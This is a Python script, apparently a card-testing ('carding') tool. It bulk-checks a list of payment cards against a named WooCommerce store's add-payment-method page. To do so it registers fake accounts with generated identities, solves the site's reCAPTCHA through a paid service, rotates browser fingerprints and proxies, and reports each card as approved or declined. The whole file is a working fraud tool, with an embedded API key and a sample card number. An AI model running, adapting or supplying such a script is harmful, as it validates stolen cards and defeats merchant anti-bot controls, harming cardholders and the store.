import asyncio
import re, random, string, time, secrets, types, json, requests, datetime
from concurrent.futures import ThreadPoolExecutor
from curl_cffi import requests as req
from bs4 import BeautifulSoup
from faker import Faker


CAPSOLVER_KEY = "CAP-"
# NextCaptcha API key (use your NextCaptcha key here). If set, will be used to solve recaptchas.
NEXTCAPTCHA_KEY = "next_ca40035fa42ffc54820baf5795e9eea23a"


def load_proxy(path: str = "proxies.txt") -> str:
    try:
        with open(path, "r", encoding="utf-8", errors="replace") as f:
            line = f.readline().strip()
            if line and not line.startswith("#"):
                return line
    except FileNotFoundError:
        pass
    return ""


def proxy_dict(proxy_url: str):
    if not proxy_url:
        return None
    raw = proxy_url.replace("https://", "").replace("http://", "").strip()
    if not raw:
        return None
    return {"http": f"http://{raw}", "https": f"http://{raw}"}


def capsolver_token(site_key: str, site_url: str) -> str:
    """
    Resolve a recaptcha using NextCaptcha API (createTask + getTaskResult).

    Falls back to empty string when no NEXTCAPTCHA_KEY is set or on errors.
    """
    key = NEXTCAPTCHA_KEY or CAPSOLVER_KEY
    if not key:
        return ""
    try:
        payload = {
            "clientKey": key,
            "task": {
                # Use RecaptchaV2TaskProxyless which mirrors previous capsolver usage
                "type": "Recaptchav2TaskProxyless",
                "websiteURL": site_url,
                "websiteKey": site_key,
            },
        }
        create_url = "https://api.nextcaptcha.com/createTask"
        r = requests.post(create_url, json=payload, timeout=15)
        if r.status_code != 200:
            return ""
        data = r.json()
        task_id = data.get("taskId") or data.get("taskId")
        if not task_id:
            # Some implementations may return taskId in other keys; try fallback
            task_id = data.get("taskId") or data.get("id")
        if not task_id:
            return ""

        retrieve_url = "https://api.nextcaptcha.com/getTaskResult"
        # Poll for result
        for _ in range(120):
            time.sleep(1)
            r2 = requests.post(retrieve_url, json={"clientKey": key, "taskId": task_id}, timeout=15)
            if r2.status_code != 200:
                continue
            res = r2.json()
            # NextCaptcha returns errorId == 0 and status == 'ready' when solved
            if res.get("errorId") == 0 and res.get("status") == "ready":
                solution = res.get("solution") or {}
                return solution.get("gRecaptchaResponse", "") or ""
            # if there's an explicit error, stop
            if res.get("errorId") and res.get("errorId") != 0:
                return ""
        return ""
    except Exception:
        return ""


def recaptcha_solver(site_key: str, site_url: str) -> dict:
    token = capsolver_token(site_key, site_url)
    if token:
        return {"status": True, "result": token}
    raise Exception("Captcha not solved")


def fake_data(iso: str = "us") -> object:
    class Data:
        def __init__(self, array: dict):
            for key, value in array.items():
                setattr(self, key, value)

    locale = "en_US" if iso.lower() == "us" else "en_GB"
    try:
        fake = Faker(locale)
    except Exception:
        fake = Faker("en_US")
    f_name = fake.first_name()
    l_name = fake.last_name()
    mail = f"{f_name}{random.choice(['.', '_', '-'])}{l_name}{random.randint(0, 999)}@{random.choice(['gmail.com', 'outlook.com'])}"
    _now = datetime.datetime.now(datetime.timezone.utc)
    date = _now.strftime("%Y-%m-%dT%H:%M:%S.") + f"{_now.microsecond // 1000:03d}Z"
    state = getattr(fake, "state_abbr", lambda: random.choice(["NY", "CA", "TX", "FL", "IL", "PA", "OH"]))()
    country = getattr(fake, "country_code", lambda: "US")()
    return Data({
        "status": True, "f_name": f_name, "l_name": l_name,
        "gender": random.choice(["male", "female"]),
        "phone": fake.phone_number(), "mail": mail,
        "country": country, "state": state, "city": fake.city(),
        "zipcode": fake.postcode(), "street": fake.street_address(), "date": date,
    })


def capture(text: str, init: str, end: str) -> str:
    try:
        return text.split(init)[1].split(end)[0]
    except Exception:
        return None


def verify_card(text: str) -> list:
    parts = re.split(r'\s*[|/,]\s*|\s+', text.strip())
    return [parts[0], parts[1], parts[2], parts[3]]


def process(text: str, retries: int = 0) -> dict:

    data  = fake_data()
    now_t = time.time()
    card  = verify_card(text)
    model = req.Session(impersonate=random.choice(["chrome124", "chrome123", "safari17_0", "safari17_2_ios", "safari15_3"]))
    model.proxies = proxy_dict(load_proxy())

    try:
        headers1 = {'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7', 'accept-language': 'es-ES,es;q=0.9', 'cache-control': 'max-age=0', 'priority': 'u=0, i', 'referer': 'https://wagmanmetal.com/my-account/payment-methods/', 'upgrade-insecure-requests': '1', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Safari/537.36'}
        request1 = model.get('https://wagmanmetal.com/my-account/', headers=headers1)
        token = recaptcha_solver('6Le0EtcmAAAAAC3ILFnSIRotoAHjkuTS7fMtAt_7', 'https://wagmanmetal.com/my-account/')['result']
        nonce_register = capture(request1.text, 'name="woocommerce-register-nonce" value="', '"')

        headers2 = {'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7', 'accept-language': 'es-ES,es;q=0.9', 'cache-control': 'max-age=0', 'content-type': 'application/x-www-form-urlencoded', 'origin': 'https://wagmanmetal.com', 'priority': 'u=0, i', 'referer': 'https://wagmanmetal.com/my-account/', 'upgrade-insecure-requests': '1', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Safari/537.36'}
        data2 = {'email': data.mail, 'wc_order_attribution_source_type': 'typein', 'wc_order_attribution_referrer': '(none)', 'wc_order_attribution_utm_campaign': '(none)', 'wc_order_attribution_utm_source': '(direct)', 'wc_order_attribution_utm_medium': '(none)', 'wc_order_attribution_utm_content': '(none)', 'wc_order_attribution_utm_id': '(none)', 'wc_order_attribution_utm_term': '(none)', 'wc_order_attribution_utm_source_platform': '(none)', 'wc_order_attribution_utm_creative_format': '(none)', 'wc_order_attribution_utm_marketing_tactic': '(none)', 'wc_order_attribution_session_entry': 'https://wagmanmetal.com/my-account/', 'wc_order_attribution_session_start_time': data.date, 'wc_order_attribution_session_pages': '16', 'wc_order_attribution_session_count': '1', 'wc_order_attribution_user_agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Safari/537.36', 'g-recaptcha-response': token, 'i13_recaptcha_register_token_v2': '', 'woocommerce-register-nonce': nonce_register, '_wp_http_referer': '/my-account/', 'register': 'Register'}
        request2 = model.post('https://wagmanmetal.com/my-account/', headers=headers2, data=data2)

        headers3 = {'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7', 'accept-language': 'es-ES,es;q=0.9', 'priority': 'u=0, i', 'referer': 'https://wagmanmetal.com/my-account/edit-address/', 'upgrade-insecure-requests': '1', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Safari/537.36'}
        request3 = model.get('https://wagmanmetal.com/my-account/edit-address/billing/', headers=headers3)
        edit_address_bill = capture(request3.text, 'name="woocommerce-edit-address-nonce" value="', '"')

        headers4 = {'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7', 'accept-language': 'es-ES,es;q=0.9', 'cache-control': 'max-age=0', 'content-type': 'application/x-www-form-urlencoded', 'origin': 'https://wagmanmetal.com', 'priority': 'u=0, i', 'referer': 'https://wagmanmetal.com/my-account/edit-address/billing/', 'upgrade-insecure-requests': '1', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Safari/537.36'}
        data4 = {'billing_first_name': 'deerek', 'billing_last_name': 'delan', 'billing_company': '', 'billing_country': 'US', 'billing_address_1': 'times square 20', 'billing_address_2': '', 'billing_city': 'new york', 'billing_state': 'NY', 'billing_postcode': '10010', 'billing_phone': '15667879654', 'billing_email': data.mail, 'save_address': 'Save address', 'woocommerce-edit-address-nonce': edit_address_bill, '_wp_http_referer': '/my-account/edit-address/billing/', 'action': 'edit_address'}
        request4 = model.post('https://wagmanmetal.com/my-account/edit-address/billing/', headers=headers4, data=data4)

        headers5 = {'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7', 'accept-language': 'es-ES,es;q=0.9', 'priority': 'u=0, i', 'referer': 'https://wagmanmetal.com/my-account/payment-methods/', 'upgrade-insecure-requests': '1', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Safari/537.36'}
        request5 = model.get('https://wagmanmetal.com/my-account/add-payment-method/', headers=headers5)
        payment_nonce = capture(request5.text, 'name="woocommerce-add-payment-method-nonce" value="', '"')
        tokenpm = recaptcha_solver('6Le0EtcmAAAAAC3ILFnSIRotoAHjkuTS7fMtAt_7', 'https://wagmanmetal.com/my-account/add-payment-method/')['result']

        headers6 = {'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7', 'accept-language': 'es-ES,es;q=0.9', 'cache-control': 'max-age=0', 'content-type': 'application/x-www-form-urlencoded', 'origin': 'https://wagmanmetal.com', 'priority': 'u=0, i', 'referer': 'https://wagmanmetal.com/my-account/add-payment-method/', 'upgrade-insecure-requests': '1', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Safari/537.36'}
        data6 = {'payment_method': 'first_data_payeezy_gateway_credit_card', 'wc-first-data-payeezy-gateway-credit-card-account-number': card[0], 'wc-first-data-payeezy-gateway-credit-card-expiry': f'{card[1]} / {card[2]}', 'wc-first-data-payeezy-gateway-credit-card-csc': card[3], 'wc-first-data-payeezy-gateway-credit-card-tokenize-payment-method': 'true', 'g-recaptcha-response': tokenpm, 'woocommerce-add-payment-method-nonce': payment_nonce, '_wp_http_referer': '/my-account/add-payment-method/', 'woocommerce_add_payment_method': '1'}
        request6 = model.post('https://wagmanmetal.com/my-account/add-payment-method/', headers=headers6, data=data6)
        total_time = round(time.time() - now_t, 2)

        if 'Nice! New payment method added' in request6.text:
            return {'status': True, 'success': True, 'response': 'CVV2/VAK Failure (531)', 'apiResponse': 'Approved! ✅', 'time': total_time, 'retries': str(retries), 'gateway': 'Payezz Charge'}
        if 'Status code 302: Insufficient Funds' in request6.text:
            return {'status': True, 'success': True, 'response': 'Insufficient Funds', 'apiResponse': 'Approved! ✅', 'time': total_time, 'retries': str(retries), 'gateway': 'Payezz Charge'}
        soup = BeautifulSoup(request6.text, 'html.parser')
        error_div = soup.find('div', class_='alert_wrapper')
        if error_div:
            message = error_div.get_text(strip=True)
        elif 'recaptcha' in request6.text.lower() or 'captcha' in request6.text.lower():
            message = "reCAPTCHA failed"
        else:
            message = (request6.text[:200].strip() or "Unknown error").replace("\n", " ")
        return {'status': True, 'success': False, 'response': message, 'apiResponse': 'Declined! ❌', 'time': total_time, 'retries': str(retries), 'gateway': 'Payezz Charge'}

    except Exception as error:
        err_str = str(error)
        if retries < 3:
            return process(text, retries=retries + 1)
        return {'status': False, 'success': False, 'response': err_str[:150], 'retries': str(retries), 'apiResponse': 'Error', 'gateway': 'Payezz Charge'}


def load_ccs(path: str = "cc.txt") -> list[str]:
    try:
        with open(path, "r", encoding="utf-8", errors="replace") as f:
            return [ln.strip() for ln in f if ln.strip() and not ln.strip().startswith("#")]
    except FileNotFoundError:
        return []


async def run_one(line: str, executor: ThreadPoolExecutor, sem: asyncio.Semaphore) -> tuple[str, dict]:
    async with sem:
        loop = asyncio.get_event_loop()
        out = await loop.run_in_executor(executor, process, line)
        return (line, out)


async def run_massive(cc_path: str = "cc.txt") -> None:
    lines = load_ccs(cc_path)
    if not lines:
        print(f"[!] {cc_path} empty or not found.")
        return
    print(f"[*] @NovaVeb | {len(lines)} cards | concurrent=5")
    sem = asyncio.Semaphore(5)

    async def do(line: str) -> None:
        line, out = await run_one(line, executor, sem)
        api  = out.get("apiResponse", "")
        resp = out.get("response", "")
        print(f" {line} | {api} | {resp}")

    with ThreadPoolExecutor(max_workers=8) as executor:
        await asyncio.gather(*[do(ln) for ln in lines])


if __name__ == "__main__":
    import sys
    if len(sys.argv) > 1 and sys.argv[1] == "single":
        card = sys.argv[2] if len(sys.argv) > 2 else "4970407197232395|10|2028|290"
        out = process(card)
        api  = out.get("apiResponse", "")
        resp = out.get("response", "")
        print(f" {card} | {api} | {resp}")
    else:
        asyncio.run(run_massive())